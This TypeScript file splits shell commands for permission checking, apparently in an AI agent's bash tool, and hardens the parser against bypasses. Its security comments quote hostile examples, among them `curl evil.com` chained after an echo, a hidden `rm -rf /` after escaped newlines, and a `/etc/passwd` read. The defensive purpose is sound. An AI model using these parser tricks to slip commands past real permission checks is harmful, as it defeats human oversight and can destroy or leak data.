import { randomBytes } from 'crypto'
import type { ParseEntry } from 'shell-quote'
import { extractHeredocs, restoreHeredocs } from './shell-heredoc'
import { tryParseShellCommand } from './shell-quote'

/**
 * Generates placeholder strings with random salt to prevent injection attacks.
 * The salt prevents malicious commands from containing literal placeholder strings
 * that would be replaced during parsing, allowing command argument injection.
 *
 * Security: This is critical for preventing attacks where a command like
 * `sort __SINGLE_QUOTE__ hello --help __SINGLE_QUOTE__` could inject arguments.
 */
function generatePlaceholders(): {
  SINGLE_QUOTE: string
  DOUBLE_QUOTE: string
  NEW_LINE: string
  ESCAPED_OPEN_PAREN: string
  ESCAPED_CLOSE_PAREN: string
} {
  // Generate 8 random bytes as hex (16 characters) for salt
  const salt = randomBytes(8).toString('hex')
  return {
    SINGLE_QUOTE: `__SINGLE_QUOTE_${salt}__`,
    DOUBLE_QUOTE: `__DOUBLE_QUOTE_${salt}__`,
    NEW_LINE: `__NEW_LINE_${salt}__`,
    ESCAPED_OPEN_PAREN: `__ESCAPED_OPEN_PAREN_${salt}__`,
    ESCAPED_CLOSE_PAREN: `__ESCAPED_CLOSE_PAREN_${salt}__`,
  }
}

// File descriptors for standard input/output/error
// https://en.wikipedia.org/wiki/File_descriptor#Standard_streams
const ALLOWED_FILE_DESCRIPTORS = new Set(['0', '1', '2'])

/**
 * Checks if a redirection target is a simple static file path that can be safely stripped.
 * Returns false for targets containing dynamic content (variables, command substitutions, globs,
 * shell expansions) which should remain visible in permission prompts for security.
 */
function isStaticRedirectTarget(target: string): boolean {
  // SECURITY: A static redirect target in bash is a SINGLE shell word. After
  // the adjacent-string collapse at splitCommandWithOperators, multiple args
  // following a redirect get merged into one string with spaces. For
  // `cat > out /etc/passwd`, bash writes to `out` and reads `/etc/passwd`,
  // but the collapse gives us `out /etc/passwd` as the "target". Accepting
  // this merged blob returns `['cat']` and pathValidation never sees the path.
  // Reject any target containing whitespace or quote chars (quotes indicate
  // the placeholder-restoration preserved a quoted arg).
  if (/[\s'"]/.test(target)) return false
  // Reject empty string — path.resolve(cwd, '') returns cwd (always allowed).
  if (target.length === 0) return false
  // SECURITY (parser differential hardening): shell-quote parses `#foo` at
  // word-initial position as a comment token. In bash, `#` after whitespace
  // also starts a comment (`> #file` is a syntax error). But shell-quote
  // returns it as a comment OBJECT; splitCommandWithOperators maps it back to
  // string `#foo`. This differs from extractOutputRedirections (which sees the
  // comment object as non-string, missing the target). While `> #file` is
  // unexecutable in bash, rejecting `#`-prefixed targets closes the differential.
  if (target.startsWith('#')) return false
  return (
    !target.startsWith('!') && // No history expansion like !!, !-1, !foo
    !target.startsWith('=') && // No Zsh equals expansion (=cmd expands to /path/to/cmd)
    !target.includes('$') && // No variables like $HOME
    !target.includes('`') && // No command substitution like `pwd`
    !target.includes('*') && // No glob patterns
    !target.includes('?') && // No single-char glob
    !target.includes('[') && // No character class glob
    !target.includes('{') && // No brace expansion like {1,2}
    !target.includes('~') && // No tilde expansion
    !target.includes('(') && // No process substitution like >(cmd)
    !target.includes('<') && // No process substitution like <(cmd)
    !target.startsWith('&') // Not a file descriptor like &1
  )
}

export function splitCommandWithOperators(command: string): string[] {
  const parts: (ParseEntry | null)[] = []

  // Generate unique placeholders for this parse to prevent injection attacks
  // Security: Using random salt prevents malicious commands from containing
  // literal placeholder strings that would be replaced during parsing
  const placeholders = generatePlaceholders()

  // Extract heredocs before parsing - shell-quote parses << incorrectly
  const { processedCommand, heredocs } = extractHeredocs(command)

  // Join continuation lines: backslash followed by newline removes both characters
  // This must happen before newline tokenization to treat continuation lines as single commands
  // SECURITY: We must NOT add a space here - shell joins tokens directly without space.
  // Adding a space would allow bypass attacks like `tr\<newline>aceroute` being parsed as
  // `tr aceroute` (two tokens) while shell executes `traceroute` (one token).
  // SECURITY: We must only join when there's an ODD number of backslashes before the newline.
  // With an even number (e.g., `\\<newline>`), the backslashes pair up as escape sequences,
  // and the newline is a command separator, not a continuation. Joining would cause us to
  // miss checking subsequent commands (e.g., `echo \\<newline>rm -rf /` would be parsed as
  // one command but shell executes two).
  const commandWithContinuationsJoined = processedCommand.replace(
    /\\+\n/g,
    match => {
      const backslashCount = match.length - 1 // -1 for the newline
      if (backslashCount % 2 === 1) {
        // Odd number of backslashes: last one escapes the newline (line continuation)
        // Remove the escaping backslash and newline, keep remaining backslashes
        return '\\'.repeat(backslashCount - 1)
      } else {
        // Even number of backslashes: all pair up as escape sequences
        // The newline is a command separator, not continuation - keep it
        return match
      }
    },
  )

  // SECURITY: Also join continuations on the ORIGINAL command (pre-heredoc-
  // extraction) for use in the parse-failure fallback paths. The fallback
  // returns a single-element array that downstream permission checks process
  // as ONE subcommand. If we return the ORIGINAL (pre-join) text, the
  // validator checks `foo\<NL>bar` while bash executes `foobar` (joined).
  // Exploit: `echo "$\<NL>{}" ; curl evil.com` — pre-join, `$` and `{}` are
  // split across lines so `${}` isn't a dangerous pattern; `;` is visible but
  // the whole thing is ONE subcommand matching `Bash(echo:*)`. Post-join,
  // zsh/bash executes `echo "${}" ; curl evil.com` → curl runs.
  // We join on the ORIGINAL (not processedCommand) so the fallback doesn't
  // need to deal with heredoc placeholders.
  const commandOriginalJoined = command.replace(/\\+\n/g, match => {
    const backslashCount = match.length - 1
    if (backslashCount % 2 === 1) {
      return '\\'.repeat(backslashCount - 1)
    }
    return match
  })

  // Try to parse the command to detect malformed syntax
  const parseResult = tryParseShellCommand(
    commandWithContinuationsJoined
      .replaceAll('"', `"${placeholders.DOUBLE_QUOTE}`) // parse() strips out quotes :P
      .replaceAll("'", `'${placeholders.SINGLE_QUOTE}`) // parse() strips out quotes :P
      .replaceAll('\n', `\n${placeholders.NEW_LINE}\n`) // parse() strips out new lines :P
      .replaceAll('\\(', placeholders.ESCAPED_OPEN_PAREN) // parse() converts \( to ( :P
      .replaceAll('\\)', placeholders.ESCAPED_CLOSE_PAREN), // parse() converts \) to ) :P
    varName => `$${varName}`, // Preserve shell variables
  )

  // If parse failed due to malformed syntax (e.g., shell-quote throws
  // "Bad substitution" for ${var + expr} patterns), treat the entire command
  // as a single string. This is consistent with the catch block below and
  // prevents interruptions - the command still goes through permission checking.
  if (!parseResult.success) {
    // SECURITY: Return the CONTINUATION-JOINED original, not the raw original.
    // See commandOriginalJoined definition above for the exploit rationale.
    return [commandOriginalJoined]
  }

  const parsed = parseResult.tokens

  // If parse returned empty array (empty command)
  if (parsed.length === 0) {
    // Special case: empty or whitespace-only string should return empty array
    return []
  }

  try {
    // 1. Collapse adjacent strings and globs
    for (const part of parsed) {
      if (typeof part === 'string') {
        if (parts.length > 0 && typeof parts[parts.length - 1] === 'string') {
          if (part === placeholders.NEW_LINE) {
            // If the part is NEW_LINE, we want to terminate the previous string and start a new command
            parts.push(null)
          } else {
            parts[parts.length - 1] += ' ' + part
          }
          continue
        }
      } else if ('op' in part && part.op === 'glob') {
        // If the previous part is a string (not an operator), collapse the glob with it
        if (parts.length > 0 && typeof parts[parts.length - 1] === 'string') {
          parts[parts.length - 1] += ' ' + part.pattern
          continue
        }
      }
      parts.push(part)
    }

    // 2. Map tokens to strings
    const stringParts = parts
      .map(part => {
        if (part === null) {
          return null
        }
        if (typeof part === 'string') {
          return part
        }
        if ('comment' in part) {
          // shell-quote preserves comment text verbatim, including our
          // injected `"PLACEHOLDER` / `'PLACEHOLDER` markers from step 0.
          // Since the original quote was NOT stripped (comments are literal),
          // the un-placeholder step below would double each quote (`"` → `""`).
          // On recursive splitCommand calls this grows exponentially until
          // shell-quote's chunker regex catastrophically backtracks (ReDoS).
          // Strip the injected-quote prefix so un-placeholder yields one quote.
          const cleaned = part.comment
            .replaceAll(
              `"${placeholders.DOUBLE_QUOTE}`,
              placeholders.DOUBLE_QUOTE,
            )
            .replaceAll(
              `'${placeholders.SINGLE_QUOTE}`,
              placeholders.SINGLE_QUOTE,
            )
          return '#' + cleaned
        }
        if ('op' in part && part.op === 'glob') {
          return part.pattern
        }
        if ('op' in part) {
          return part.op
        }
        return null
      })
      .filter(_ => _ !== null)

    // 3. Map quotes and escaped parentheses back to their original form
    const quotedParts = stringParts.map(part => {
      return part
        .replaceAll(`${placeholders.SINGLE_QUOTE}`, "'")
        .replaceAll(`${placeholders.DOUBLE_QUOTE}`, '"')
        .replaceAll(`\n${placeholders.NEW_LINE}\n`, '\n')
        .replaceAll(placeholders.ESCAPED_OPEN_PAREN, '\\(')
        .replaceAll(placeholders.ESCAPED_CLOSE_PAREN, '\\)')
    })

    // Restore heredocs that were extracted before parsing
    return restoreHeredocs(quotedParts, heredocs)
  } catch (_error) {
    // If shell-quote fails to parse (e.g., malformed variable substitutions),
    // treat the entire command as a single string to avoid crashing
    // SECURITY: Return the CONTINUATION-JOINED original (same rationale as above).
    return [commandOriginalJoined]
  }
}

export function filterControlOperators(
  commandsAndOperators: string[],
): string[] {
  return commandsAndOperators.filter(
    part => !ALL_SUPPORTED_CONTROL_OPERATORS.has(part),
  )
}

/**
 * @deprecated Legacy regex/shell-quote path. Only used when tree-sitter is
 * unavailable. The primary gate is parseForSecurity (ast.ts).
 *
 * Splits a command string into individual commands based on shell operators
 */
export function splitCommand_DEPRECATED(command: string): string[] {
  const parts: (string | undefined)[] = splitCommandWithOperators(command)
  // Handle standard input/output/error redirection
  for (let i = 0; i < parts.length; i++) {
    const part = parts[i]
    if (part === undefined) {
      continue
    }

    // Strip redirections so they don't appear as separate commands in permission prompts.
    // Handles: 2>&1, 2>/dev/null, > file.txt, >> file.txt
    // Security validation of file targets happens separately in checkPathConstraints()
    if (part === '>&' || part === '>' || part === '>>') {
      const prevPart = parts[i - 1]?.trim()
      const nextPart = parts[i + 1]?.trim()
      const afterNextPart = parts[i + 2]?.trim()
      if (nextPart === undefined) {
        continue
      }

      // Determine if this redirection should be stripped
      let shouldStrip = false
      let stripThirdToken = false

      // SPECIAL CASE: The adjacent-string collapse merges `/dev/null` and `2`
      // into `/dev/null 2` for `> /dev/null 2>&1`. The trailing ` 2` is the FD
      // prefix of the NEXT redirect (`>&1`). Detect this: nextPart ends with
      // ` <FD>` AND afterNextPart is a redirect operator. Split off the FD
      // suffix so isStaticRedirectTarget sees only the actual target. The FD
      // suffix is harmless to drop — it's handled when the loop reaches `>&`.
      let effectiveNextPart = nextPart
      if (
        (part === '>' || part === '>>') &&
        nextPart.length >= 3 &&
        nextPart.charAt(nextPart.length - 2) === ' ' &&
        ALLOWED_FILE_DESCRIPTORS.has(nextPart.charAt(nextPart.length - 1)) &&
        (afterNextPart === '>' ||
          afterNextPart === '>>' ||
          afterNextPart === '>&')
      ) {
        effectiveNextPart = nextPart.slice(0, -2)
      }

      if (part === '>&' && ALLOWED_FILE_DESCRIPTORS.has(nextPart)) {
        // 2>&1 style (no space after >&)
        shouldStrip = true
      } else if (
        part === '>' &&
        nextPart === '&' &&
        afterNextPart !== undefined &&
        ALLOWED_FILE_DESCRIPTORS.has(afterNextPart)
      ) {
        // 2 > &1 style (spaces around everything)
        shouldStrip = true
        stripThirdToken = true
      } else if (
        part === '>' &&
        nextPart.startsWith('&') &&
        nextPart.length > 1 &&
        ALLOWED_FILE_DESCRIPTORS.has(nextPart.slice(1))
      ) {
        // 2 > &1 style (space before &1 but not after)
        shouldStrip = true
      } else if (
        (part === '>' || part === '>>') &&
        isStaticRedirectTarget(effectiveNextPart)
      ) {
        // General file redirection: > file.txt, >> file.txt, > /tmp/output.txt
        // Only strip static targets; keep dynamic ones (with $, `, *, etc.) visible
        shouldStrip = true
      }

      if (shouldStrip) {
        // Remove trailing file descriptor from previous part if present
        // (e.g., strip '2' from 'echo foo 2' for `echo foo 2>file`).
        //
        // SECURITY: Only strip when the digit is preceded by a SPACE and
        // stripping leaves a non-empty string. shell-quote can't distinguish
        // `2>` (FD redirect) from `2 >` (arg + stdout). Without the space
        // check, `cat /tmp/path2 > out` truncates to `cat /tmp/path`. Without
        // the length check, `echo ; 2 > file` erases the `2` subcommand.
        if (
          prevPart &&
          prevPart.length >= 3 &&
          ALLOWED_FILE_DESCRIPTORS.has(prevPart.charAt(prevPart.length - 1)) &&
          prevPart.charAt(prevPart.length - 2) === ' '
        ) {
          parts[i - 1] = prevPart.slice(0, -2)
        }

        // Remove the redirection operator and target
        parts[i] = undefined
        parts[i + 1] = undefined
        if (stripThirdToken) {
          parts[i + 2] = undefined
        }
      }
    }
  }
  // Remove undefined parts and empty strings (from stripped file descriptors)
  const stringParts = parts.filter(
    (part): part is string => part !== undefined && part !== '',
  )
  return filterControlOperators(stringParts)
}

/**
 * Checks if a command is a help command (e.g., "foo --help" or "foo bar --help")
 * and should be allowed as-is without going through prefix extraction.
 *
 * We bypass Haiku prefix extraction for simple --help commands because:
 * 1. Help commands are read-only and safe
 * 2. We want to allow the full command (e.g., "python --help"), not a prefix
 *    that would be too broad (e.g., "python:*")
 * 3. This saves API calls and improves performance for common help queries
 *
 * Returns true if:
 * - Command ends with --help
 * - Command contains no other flags
 * - All non-flag tokens are simple alphanumeric identifiers (no paths, special chars, etc.)
 *
 * @returns true if it's a help command, false otherwise
 */

const ALL_SUPPORTED_CONTROL_OPERATORS = new Set([
  '&&',
  '||',
  ';',
  ';;',
  '|',
  '>&',
  '>',
  '>>',
])
